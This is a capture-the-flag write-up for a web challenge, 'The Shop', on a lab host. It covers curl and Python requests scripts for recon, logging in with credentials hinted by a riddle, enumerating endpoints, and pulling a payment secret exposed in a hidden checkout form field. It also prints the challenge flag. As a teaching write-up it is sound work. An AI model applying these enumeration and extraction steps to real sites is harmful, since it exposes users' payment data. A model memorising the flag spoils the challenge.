# The Shop (MCTF)

- **Category:** Web
- **Target:** `http://10.240.10.158`
- **Flag:** `MCTF26{S4f3_An0nym0us_p4yment}`

## Summary

The challenge riddle gives credentials for the shop user (`mage` / `fireball`). After login, the account page shows a saved “Enchanted Vault Sigil” masked in the UI, ending with `ment}`. Adding an item and visiting checkout reveals the full sigil in a hidden `payment_method` form field, which contains the flag.

## Recon / commands run

### Initial probing

```bash
curl -sS -m 8 http://10.240.10.158/ | head -120
curl -sS -m 8 -i http://10.240.10.158/login | head -60
curl -sS -m 8 http://10.240.10.158/login | sed -n '/<main/,/<\/main>/p' | head -120
```

Observed: “The Gilded Cauldron” shop; login form fields are `username` and `password`.

### Login with riddle credentials

Riddle hint: “mage was the name… fireball was the pass”.

```python
python3 - <<'PY'
import requests
s=requests.Session()
base='http://10.240.10.158'
r=s.post(f'{base}/login', data={'username':'mage','password':'fireball'}, allow_redirects=True)
print(r.status_code, r.url)
print('mage' in r.text.lower(), 'logout' in r.text.lower())
PY
```

Output:

```text
200 http://10.240.10.158/
True True
```

### Authenticated endpoint discovery

```python
python3 - <<'PY'
import requests,re
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
r=s.get(base+'/')
links=set(re.findall(r'href="([^"]+)"', r.text))
print(sorted(links))
PY
```

Output included: `/account`, `/cart`, `/orders`, `/potion/*`, `/logout`.

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
for p in ['/account','/profile','/orders','/cart','/contact','/bard','/messages','/support','/inbox','/checkout','/pay','/payment','/api','/api/card','/api/account','/contact-bard','/message','/send']:
    r=s.get(base+p)
    print(p, r.status_code)
PY
```

Interesting: `/account` 200, `/orders` 200, `/cart` 200, `/checkout` 200.

### Inspect account (masked payment card)

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
r=s.get(base+'/account')
print(r.text)
PY
```

Observed in account page:

- Saved payment method: “Enchanted Vault Sigil”
- Masked sigil: `•••••••••••••••••••••••••ment}`
- Issuer: Royal Bank of Eldoria

### Add item to cart and inspect checkout

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
s.post(f'{base}/cart/add/health', data={'qty':'1'})
r=s.get(base+'/checkout')
print(r.status_code)
m=r.text[r.text.find('<main'):r.text.find('</main>')+7]
print(m[2800:6000])
PY
```

Observed checkout form:

```html
<form method="post" action="/payment/pay">
  <input type="hidden" name="order_id" value="2">
  <input type="hidden" name="amount" value="25">
  <input type="hidden" name="sig" value="ff1ed8691ecfcdf7040243a253224bb4492bd88e4a9548f767151f2604a2345a">
  <input type="hidden" name="payment_method" value="MCTF26{S4f3_An0nym0us_p4yment}">
  <button class="btn wide">Continue to the Arcane Payment Gateway ❧</button>
</form>
```

## Final extraction

```python
python3 - <<'PY'
import requests, re
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
s.post(f'{base}/cart/add/health', data={'qty':'1'})
r=s.get(base+'/checkout')
print(re.search(r'name="payment_method" value="([^"]+)"', r.text).group(1))
PY
```

Output:

```text
MCTF26{S4f3_An0nym0us_p4yment}
```